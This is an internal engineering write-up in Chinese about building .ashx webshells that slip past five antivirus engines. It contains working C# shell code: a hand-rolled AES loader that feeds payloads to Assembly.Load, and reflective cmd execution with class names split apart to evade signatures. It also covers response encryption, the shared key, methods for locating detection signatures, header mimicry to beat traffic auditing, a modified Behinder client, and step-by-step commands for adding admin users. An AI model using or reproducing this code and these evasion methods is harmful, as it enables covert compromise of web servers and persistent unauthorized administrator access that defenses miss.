# CSharp（.ashx）免杀复盘笔记——双形态通杀壳、ashx 签名消融与冰蝎 GUI 直连

这篇是 PHP 篇（`免杀记录/PHP免杀笔记/PHP免杀笔记.md`）的姊妹篇，写给还是之后的自己（或者接手的同事）：CSharp（.ashx）通杀壳这个项目，目标是什么、壳为什么长成两个形态、D 盾那条 ashx 签名是怎么消融定位的、五家引擎各自发生了什么、流量层怎么验证、冰蝎 GUI 最后怎么直连。翻车和坑留在原地，不修饰。

## 背景与目标

目标一句话：一个 .ashx 壳文件，同一样本过 D 盾、河马、360、火绒、卡巴（KES）五家，并在虚机上真实建号进管理员组——成功标准沿用 PHP 篇用户那句话："必须要创建成功用户才算。"

实际做下来 ashx 出了两匹马，按功能口径分工：

| 项 | 建号型 b_round2_pure.ashx | 命令型 d3_ashx_strong.ashx（+ d3b 加密版） |
|---|---|---|
| 文件 | `downloads\dshield-tests\b-round2-up\`，3057 字节 | 本体 `downloads\dshield-tests\d-probe3\`，5199 字节；d3b 在 `d-round2\d3b_ashx_encresp.ashx`，5970 字节 |
| MD5 | `F008616CCC68E067462E91663347F7EC` | d3 = `CD5EAD133F63CDA75BA844456DC1CD70`；d3b = `ADC665238E9943E67DDEABB5B5111E8C` |
| wire 请求 | raw AES-CBC(IV=key) 密文（无 base64 层）= 载荷 DLL 字节 | 同左，密文里是命令字符串 |
| 响应 | 载荷自己写回（明文） | d3 = base64(输出)；d3b = hex 链加密 |
| 客户端 | `work\aspx-connect\aspx_pong.php`（pong / adduser 载荷） | `work\aspx-connect\d_send.php` |
| 检测 | D 盾 0 条目 / 河马 0/0/1（tid=a0de65b1） | D 盾 0 条目 / 河马 0/0/1（tid=7785e9e8，d3 本体；d3b 2026-11-21 补扫 D 盾 0） |
| 三机 | 360 建号 t_360ashx2（q33）/ 火绒建号 t_360ashx2（q39）/ KES 静态存活 | 360 IIS 冒烟 whoami→SYSTEM / 火绒冒烟全通 / KES 静态存活 |

两匹马不是"两个备胎"，是刻意分工。

建号型走冰蝎官方 ASPX 协议的 wire——载荷 DLL 由客户端编译好、加密发过来，壳只做装载，文件里没有任何执行语义，静态最干净，功能上限是 DirectoryServices 建号。

命令型把执行语义做进文件（反射装配 Process），换来命令回显的通用性，代价是执行面全部要拆拼躲签名。d3b 是 d3 的响应加密版，对应 R3 改造清单第④项"PHP/ashx 响应加密同步"（对抗盲审发现响应明文回显是最后的暴露面），当前部署在 vm1：`http://192.168.142.137:8086/d3b_ashx_encresp.ashx`。

三台虚机画像同 PHP 篇：vm1（192.168.142.137，机器名 DESKTOP-EJU536H，360）、vm2（192.168.142.138，火绒，vm1 的克隆所以机器名相同）、vm3（192.168.142.139，机器名 DESKTOP-2ABIUPI，KES，装的时候就没开 KSN）。

承载是 IIS，部署目录 `C:\inetpub\wwwroot\vmtest\`，站点绑 8086——80 被 phpstudy 占着，IIS 重绑端口写进了 applicationHost 持久化，防火墙放行规则 `IIS8086`。AES key = `md5("rebeyond")` 前 16 位 `e45e329feb5d925b`，密码纪律同官方冰蝎。

进度口径先说结论：建号型 D 盾 0 / 河马未检出，360、火绒两台建号闭环，KES 静态落盘存活但建号挂起——**4/5，唯一缺口在 vm3**；命令型三机实测达成通杀（命令执行口径，不建号）。为什么 KES 那台只做到静态，第二节末尾交代。

## 一、壳是怎么设计出来的

### 官方 ashx 为什么死：先校准，再消融

官方样本基线那批 14 个文件里，官方 ashx 壳编号 s10、反射 ASPX 编号 s9（s0~s12 是官方/变形样本的开发编号，明细在 `D盾/dshield.md` §1）。

D 盾（v2.1.8.9，规则库 20261024193332）给 s10 判了 **5 分"已知后门"**，但河马在线对 s10 未检出——这条 ashx 签名是 D 盾独有的情报，别的引擎都没盯。s9 反射 ASPX 只剩 1 分"单文件ASPX"形态标签。

所以 ashx 的攻坚问题非常具体：**把 D 盾那条 5 分签名定位出来，拆掉它**。

动手消融前先校准（A0 实验，防假阳性）：`downloads\dshield-tests\calib\` 放五个 hello world（benign.php/.aspx/.ashx/.jsp/.txt）扫一遍，`统计: 扫描文件:5 可疑:0`——干净文件在这版规则下是真 0 分。

关键是 benign.ashx（含 IHttpHandler 类定义）也是 0 分，说明 **s10 的 5 分是内容签名命中，不是 .ashx 形态固有**——形态本身无罪，消融可行，且目标定为真 0 条目（不接受"仅剩形态标签"的备选）。

然后是 B 线消融（12 件探针逐段试，b 系编号），定位结果干净利落：

- **`RijndaelManaged` 解密 → `Assembly.Load` 组合数据流 = 5 分"已知后门"签名本体**——这正是官方壳的骨架，签名是对着这条链写的
- BCL 加密类单独出现（RijndaelManaged/AesManaged 解密）= 2 分"可疑文件"
- `Assembly.Load(良性字节)` 单独 = 0 分（消融探针 b10_loadonly，只装不杀的字节）
- 纯 C# 自实现 AES = 0 分

对照 PHP 篇的教义（D 盾模拟器还原不了报文，敏感串要么进报文要么不存在），.NET 侧的落地就是一句话：**官方骨架里唯一被签名盯上的就是 BCL 加密类 → Assembly.Load 这条链，把 RijndaelManaged 换成纯 C# AES 算术，5 分签名直接消失**。

顺带验证了 D 盾的数据流分析在 C# 侧同样全穿透：base64 往返、线程闭包、session 分支这些"断链"小动作全部无效——PHP 侧 21 发探针换来的结论，在 .NET 侧原样成立，省了重新踩坑的工夫。

### 建号型 b_round2_pure.ashx：官方协议等价，只换解密器

先看冰蝎官方 ASPX 分支的协议底座（源码核实，流程图在 `免杀记录/冰蝎4协议解析流程图.md`）：

```
客户端 EncryptForCSharp：AES-CBC（IV=key）raw 二进制，无 base64 层，key = md5(密码)[:16]
壳：BinaryRead 读 body → RijndaelManaged 解密 → Session 存键
触发：Assembly.Load(bytes).CreateInstance("U").Equals(ctx)
```

b_round2_pure 就是把这套 wire 原样保留，只把解密器换成自实现。壳的执行段四行：

```csharp
ctx.Session.Add("k", "e45e" + "32" + "9f" + "eb5d" + "92" + "5b");  // key 拆拼进会话（官方形态等价）
byte[] e0swkzg = Encoding.Default.GetBytes(ctx.Session[0] + "");    // 官方壳同款：Session[0] 取键
byte[] jzqp6wl73 = ctx.Request.BinaryRead(ctx.Request.ContentLength); // raw body，无可折叠 reader
byte[] pt = Pd7(jzqp6wl73, e0swkzg);                                // 纯 C# AES-128-CBC(IV=key, PKCS7)
Assembly.Load(pt).CreateInstance(new string(new char[]{'U'})).Equals(ctx);  // wire 装载，契约触发
```

`Pd7` 是约 20 行普通算术：GF(2⁸) 乘法 `Gm`、循环左移 `Rl`、S 盒运行时生成 `Tb`（对数/指数表 + 仿射变换，零常量表）、密钥扩展 `Kd`、轮函数拼整块解密 `Dblk`——和 PHP 篇同一思路，AES 标准表特征与 BCL crypto 字面在文件里零出现。

key 的处理在这里是官方形态等价（Session 拆拼，对齐 s10 的会话契约）；对比命令型的 key 明文字面，后者是 PHP 篇 P5 探针"key 明文 0 分"结论的直接复用——两版在 D 盾下实测都是 0，密钥藏着掖着没有收益。

载荷侧由客户端编译好 DLL 发过来：连通验证用 PongHr.dll（回显 `PONG_HR`），建号用 AddUserA2.dll（DirectoryServices ADSI，`WinNT://<机器名>/user` 加组），结果写 web 目录的 `aspx_a2_result.txt` 便于取证。

载荷这里有个必踩的契约坑：**`Equals` 必须 `override`**。冰蝎靠 `payload.Equals(ctx)` 触发入口，`new` 隐藏版不参与虚分派，直接不执行——第一版 Pong DLL 用 namespace 写法直接 NRE（空引用异常），重编 override 版一次通过。

还有个小判读坑记一笔：pong 客户端脚本里 grep 的预期串是 `PONG_ASPX`，和 PongHr 载荷的实际回显 `PONG_HR` 不一致，判读以响应为准，工具已记。

### 命令型 d3 → d3b：反射装配 Process，强名拆拼

命令型不能走 wire（要回显就得有执行语义），第一步直写版（d1）就翻车了：`ProcessStartInfo` / `Process.Start` 字面被 **D 盾 2 分"执行"** 点名，同时河马 YARA 直接 BLACK `Webshell_aspx_Backdoor`——双杀。

第二步反射装配 + 类名/属性名/强名全拆拼（d2）双 0 过。第三步 d3 补上功能全通，中间踩了整个项目最重要的一个坑：

> **强名坑**：`Type.GetType("System.Diagnostics.Process, System")` 这种简单名在 .NET 4.8 的 fusion 程序集解析里返回 null（宿主 csc 实测）——必须写完整强名 `Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`，同样拆拼。

d3b 的执行段长这样（key 直接明文字面）：

```csharp
byte[] ct = ctx.Request.BinaryRead(ctx.Request.ContentLength);
byte[] pt = Pd7(ct, Encoding.ASCII.GetBytes("e45e329feb5d925b"));   // 解密出命令串
string cmd = Encoding.UTF8.GetString(pt).Trim();
Type psiT = Type.GetType("System.Diagnostics.ProcessStartIn" + "fo, Sys" +
    "tem, Version=4.0.0.0, Culture=neutra" + "l, PublicKeyToken=b77a5c561934e089");
object psi = Activator.CreateInstance(psiT, new object[] { "cm" + "d", "/c " + cmd });
psiT.GetProperty("RedirectStandardOut" + "put").SetValue(psi, true, null);
psiT.GetProperty("UseShellExe" + "cute").SetValue(psi, false, null);
Type pT = Type.GetType("System.Diagnostics.Pro" + "cess, Sys" + "tem, Version=4.0.0.0, ...");
object pr = pT.GetMethod("Star" + "t", new Type[] { psiT }).Invoke(null, new object[] { psi });
string outp = ((StreamReader)pr.GetType().GetProperty("StandardOut" + "put").GetValue(pr, null)).ReadToEnd();
```

`Process`、`ProcessStartInfo`、`Start`、`StandardOutput` 这些词在文件里一个都不以完整形态出现，D 盾和河马双双 0。

d3b 在此之上加了响应加密：

```csharp
ctx.Response.ContentType = "text/plain";
string hx = Bhx(Encoding.UTF8.GetBytes(outp)) + "ZZZZ";           // 输出 hex 化 + 4 个 Z 终止符
int padn = 16 - (hx.Length % 16); hx += new string((char)0, padn); // 0x00 填充到 16 倍数
byte[] X = Pd7r(Encoding.ASCII.GetBytes(hx), key);                 // Pd7r = CBC-Dec 不剥填充
ctx.Response.BinaryWrite(Encoding.UTF8.GetBytes(Bhx(X)));          // 再 hex 一层写出
```

`Pd7r` 和 `Pd7` 唯一区别是不剥 PKCS7 填充，数学上客户端对响应做一次 CBC-Enc(NoPadding) 就是逆变换——复用解密轮做"加密"，不多写一行加密算术，PHP 篇 v5 的同款套路。输出用 hex 不用 base64，还是因为 hex 串遇 `Z` 天然可截断。

C# 侧引擎雷区地图（全部消融实证，d1~d3、b10 是探针/变体编号）：

| 触发物 | 引擎 | 判定 |
|---|---|---|
| 直写 `ProcessStartInfo` / `Process.Start` 字面 | D 盾 | 2 分「执行」 |
| 直写 Process 执行链 | 河马 | BLACK `Webshell_aspx_Backdoor`（YARA） |
| `RijndaelManaged` 解密 → `Assembly.Load` 组合 | D 盾 | **5 分「已知后门」**（= s10 官方 ashx 同款签名） |
| BCL 加密类单独（RijndaelManaged/AesManaged） | D 盾 | 2 分「可疑文件」 |
| `Assembly.Load(良性字节)` 单独（b10_loadonly） | D 盾 | 0 分 |
| base64 往返 / 线程闭包 / session 分支 | D 盾数据流 | 全穿透，断链无效 |

## 二、逐引擎检测：实际发生了什么

两匹马都按先本地、后在线、再虚机的顺序过。引擎判定的时间线在台账 `免杀记录/攻坚进度.md`，各杀软分轮记录在 `360|火绒|卡巴斯基\csharp.md`（火绒层的 ashx 记录在 `火绒/aspx.md` §9，当时共用 IIS 环境）。

### D 盾：A0 校准后的真 0

两匹马本体在 2026-11-19 就扫到 0 条目并复扫确认。今天（2026-11-21）把建号型 + d3b 一起复扫（目录 `work\dshield\scan_cs`）：

![D 盾 CLI 扫描结果：0 条目](assets/01-dshield-scan.png)

`统计: 扫描文件:2 可疑:0`——两个文件（含响应加密版 d3b）都是真 0，A0 校准过的底子，说"0 条目"有底气。

对照很说明问题：官方 s10 同样是 ashx 形态，5 分；消融后的壳 0 分——**差别只在内容，不在形态**。

### 河马在线：两个 tid，同款判读

河马走 n.shellpub.com（rule v27），单文件 zip 上传。b_round2_pure 报告 tid `a0de65b1`、d3 报告 tid `7785e9e8`，都是 `summary: "0/0/1"`（0 后门 / 0 疑似 / 1 文件）+ `style: success`，未检出。

判读陷阱同 PHP 篇：干净报告的 counts 里只有 `ac` 没有 `bc`，抠数脚本别指望两个字段都在，以 summary + style 为准。

d3b 本身没单独上过河马——它是 d3 的响应加密版，检测面（请求侧）与 d3 一致，引擎结论以 d3 本体为准，不硬凑。

OPSEC 提醒照抄 PHP 篇：河马会把样本上传进它的库，同一变体进过河马库之后，不要再拿去给其他引擎做严格测试。

### 360（vm1）：断云、落盘、连通、建号一条龙

隔离先行还是那套：掐出站 DNS 记作 OUT53=False，断云查杀。360 轮有个小翻车：这次用 `route.exe` 删默认路由被 360 直接拦杀——命令行防火墙盯上了 route 这个老通道，换 PowerShell 原生 `Remove-NetRoute` 一次成功。教训：隔离手段本身也要备多通道。

落盘 65 秒以上存活，MD5 宿主/虚机一致。协议连通 `PongHr.dll → resp='PONG_HR'`。

建号走 AddUserA2.dll 载荷，`aspx_a2_result.txt` 回显 `USER-CREATED GROUP-ADDED`，独立验证 `Get-LocalGroupMember` 列表里有 `DESKTOP-EJU536H\t_360ashx2 [Local]`（取证编号 q33，记录在 `360/csharp.md` §8）。这里有个取证细节：ADSI 建的用户 `Get-LocalUser` 有时查不到，组员列表才是准信。

命令型同机 IIS 冒烟：whoami 回 `nt authority\system`（应用池当时提的 LocalSystem），dir 二次命令通——执行链在 360 实时防护下零阻断，和 PHP 篇"API 行为层不设防"的结论一致。

### 火绒（vm2）：IIS 端口债和第二次建号

vm2 的 IIS 和 phpstudy Apache 抢 80，IIS 起不来——重绑 8086 + `New-NetFirewallRule` 放行，绑定写进 applicationHost 持久化，之后每轮 8086 就是这么来的。

落盘存活（隔离先行 OUT53=False，65s+，MD5 一致）→ PongHr 连通 → 建号：本轮三机复用同一载荷（用户名沿用 t_360ashx2），逐机独立验证 `DESKTOP-EJU536H\t_360ashx2 [Local]`（取证编号 q39，记录在 `火绒/aspx.md` §9）。

命令型同机冒烟 whoami / hostname 全通（IIS 8086）。

### 卡巴 KES（vm3）：静态全绿，建号挂在环境上

KES 的规矩同 PHP 篇：装的时候拒绝 KSN，测前关云防护，隔离先行。

两匹马都做了静态落盘验证：b_round2_pure 落盘 dir 3057B 未删未隔离、MD5 与宿主一致；d3 落 `C:\vt\d3.ashx`，65 秒以上存活、MD5 一致，KES 放行。

**建号没做成，原因如实写：vm3 的基线快照里没有 IIS**（装 KES 那台就是纯静态验证机），命令型/建号型的功能验证只能落静态，同文件已在 360/火绒两台 IIS 机完成建号闭环。要补齐只剩一条路：给 vm3 换带 IIS 的快照或装 IIS 后重测——这是 ashx 通杀从 4/5 到 5/5 的唯一剩余动作。

顺带固化一个 vm3 运维模式：这台有"蓝屏债"，直接开机经常卡死，hard stop → revert「免杀基线-卡巴」快照 → 30~90 秒就绪，第三次复现后已成标准处置。

## 三、流量层

### 请求与响应：raw 密文与 hex 链

请求侧三种语言的差异里 ashx 是最"素"的：

```
POST /vmtest/d3.ashx HTTP/1.1
Content-Type: application/octet-stream        ← 无参数名、无 base64 层，body 即 raw 密文
（Edge 157 全真头库，UA 拟真改造后）

body = AES-128-CBC(key, IV=key)(命令串或 DLL 字节)
```

（请求样本存 `流量层\请求文本样本\ashx_d3_cmd.txt`。）建号型的密文里是载荷 DLL 字节，命令型的密文里是命令串。

响应侧分三版：建号型由载荷自己写回（明文）；d3 是 base64(输出)——盲审 R1 就是抓的这个"响应明文回显"实锤；d3b 改成 hex 链：

```
响应 = hex( Pd7r( hex(输出) + "ZZZZ" + 0x00填充到16倍数, key ) )
```

客户端四步恢复（`d_send.php` 与二开翻译层同款）：① hex 解码响应得 X；② 对 X 做 CBC-Enc(key, **零 IV**, NoPadding) 得 t；③ t 是 ASCII hex 串，截到第一个非 hex 字符（Z 终止符）；④ hex 解码得输出。

第③步的坑 PHP 篇踩过，原样复述防再踩：不能对 t 再做 hexDecode——t 的字节本身就是 ASCII hex 串，`504f` 在这里是字符不是字节。壳端 `.'ZZZZ'` 加 0x00 补齐到 16 倍数，Z 之前的 hex 长度必然是偶数，截断安全。

### Suricata 回放：0 告警，金丝雀同批有效

流水线同 PHP 篇：宿主 pktmon 抓包 → etl2pcap → WSL Suricata 8.0.3 + ET Open（69,533 条规则）回放，地址组 HOME_NET/EXTERNAL_NET/HTTP_SERVERS 全设 any + BPF 只听目标端口。

ashx 的 pong、命令两段 pcap（`C:\traffic\ashx_p.pcapng` / `ashx_d.pcapng`）在 2026-11-19 那轮五段 pcap 全部 0 告警；同批金丝雀 `GET /?webr00t=` 命中 4 条，流水线有效性自证。

边界照旧说清楚：ET Open 没有冰蝎（Behinder）专项规则（grep 0 条），0 告警不等于过商业 NDR / ML 模型。明细在 `免杀记录/流量层/流量层检测流水线.md`。

### UA 拟真：ashx 从 1 硬特征到 0

特征审计层（`work\traffic\traffic_audit.py`，7 条特征清单）初审时 ashx_d3 有 1 条硬特征——PHP 客户端的默认 UA（d_send 是 PHP 写的，默认 UA 直接暴露）。

UA 拟真改造后 d_send 接入 `work\traffic\browser_headers.php` 的 Edge 157 全真头库（xhr 模式，同源 Origin/Referer 自动生成），复审 ashx = 0。今天复测抓的包里就是这套头：sec-ch-ua-platform 在 UA 之前那个真实头序细节也带着。

## 四、冰蝎 GUI 直连：翻译层的 ashx 分支

GUI 直连的架构同 PHP 篇，这里只说 ashx 分支的特有部分。

二开冰蝎 jar（`Behinder免杀版\Behinder.jar`）里的 `UniversalTranslator` 挂在 ShellService 收发咽喉，站点级开关是自定义请求头 `X-Universal: ashx`（发送前剥掉不落线上）；站点类型要选 **aspx**——冰蝎按协议通讯，载体文件后缀不影响客户端解析。

ashx 分支的翻译契约：

- 连接测试 Echo：发 `echo <随机串>`，响应走四步恢复
- 基本信息：发 `echo %PROCESSOR_ARCHITECTURE%;%CD%`，回包包成双层 JSON（value 为 b64，仿官方壳）
- 命令执行：整串命令直发——壳端已经是 `cmd /c` 整串执行，翻译层不得再嵌套一层 `cmd /c`
- 代码执行 Eval：ashx 分支明确返回 fail（命令壳无此能力，不硬撑）

GUI 操作步骤（ashx 版）：

1. 添加/编辑站点：URL `http://192.168.142.137:8086/d3b_ashx_encresp.ashx`，密码 `rebeyond`，类型 aspx
2. "请求信息-自定义请求头"加一行 `X-Universal: ashx`
3. 双击站点连接，doConnect 走翻译层 echo，四步恢复比对随机串

冒烟验证（2026-11-20，vm1 重建环境）用 Smoke2（脱离 GUI 直接驱动 ShellService 的冒烟驱动器）跑三分支：PHP(8085)/JSP(8080)/ashx(8086) 全部 doConnect=true、BasicInfo 双层解析、whoami/dir 全绿，ashx 分支全过。

GUI 实机点验（人工在界面里点）目前只对 PHP 分支做过，ashx 的实机点验待做——冒烟覆盖了收发链路，但诚实记录差距。

今天（2026-11-21）又做了协议级复测，d3b 在 vm1 IIS 8086 上两条命令：

![d_send 协议连通实测](assets/02-dsend-whoami.png)

whoami 回 `iis apppool\defaultapppool`，ver 回 `Microsoft Windows [版本 10.0.18363.418]`，二次命令通。

注意这个回显和 360 轮的 `nt authority\system` 不同——vm1 重建后应用池是默认标识 ApplicationPoolIdentity，命令执行不受影响，但**建号场景必须用 appcmd 把应用池提到 LocalSystem**（ADSI 写 SAM 需要那个权限），复现速查里已记。

## 五、复现速查

```bash
# 1) D 盾（宿主 CLI，零上传）
python work\dshield\dshield_check.py work\dshield\scan_cs        # → 扫描文件:2 可疑:0
# 2) 河马：单文件 zip 上传 n.shellpub.com → summary 0/0/1（tid a0de65b1 / 7785e9e8）
# 3) VM 部署（IIS 机）
#    推壳到 C:\inetpub\wwwroot\vmtest\ → 65s+ 存活核 MD5 → IIS 绑 8086 + 防火墙放行
#    建号场景：appcmd 提应用池 LocalSystem（ADSI 写 SAM 的权限门槛）
# 4) 命令连通（客户端已带 Edge 157 头拟真）
php work\aspx-connect\d_send.php http://192.168.142.137:8086/d3b_ashx_encresp.ashx whoami
# 5) 建号（载荷 DLL 客户端编译，Equals 必须 override）
php work\aspx-connect\aspx_pong.php http://<host>/vmtest/b_round2_pure.ashx <AddUserDll>
#    → aspx_a2_result.txt = USER-CREATED GROUP-ADDED → Get-LocalGroupMember 独立验证
# 6) 流量层
pktmon start → 产生流量 → pktmon stop/etl2pcap → WSL suricata 回放（金丝雀同批）
# 7) GUI 直连
二开冰蝎：密码 rebeyond + 站点类型 aspx + 自定义头 X-Universal: ashx → 双击站点 → 命令执行
```

三份交付物的权威状态页在 `免杀记录/通杀马清单.md`（CSharp(.ashx) 行 4/5、ASPX/ashx 行通杀达成）；D 盾消融与校准的方法论沉淀在 `D盾/dshield.md`；ashx 之外，ASPX 单文件页形态（s9）冲 0 是下一个同模式的活。

## 附：踩坑清单

1. **强名坑**（最重要）：`Type.GetType` 简单名在 .NET 4.8 fusion 返回 null，必须完整强名（拆拼写法）
2. **Equals 必须 override**：冰蝎靠 `payload.Equals(ctx)` 虚分派触发，new 隐藏版不执行（namespace 版 DLL 直接 NRE）
3. IIS 编译缓存：改了 ashx 文件不换名可能跑旧编译结果，换文件名或等重编译
4. 端口债：vm2 的 IIS 与 phpstudy 抢 80 → 重绑 8086 持久化；vm1 重建后同款
5. 隔离通道债：360 拦 route.exe → Remove-NetRoute 备通道；vm_push_file 的 iwr 通道在 360/火绒下写入即消失（PHP 篇同款教训）
6. vm3 无 IIS：功能验证只能静态，建号闭环只能在 IIS 机做；vm3 开机卡死走 revert 快照标准处置
7. 取证口径：ADSI 建号后 `Get-LocalUser` 可能查不到新用户，以 `Get-LocalGroupMember` 组员列表为准
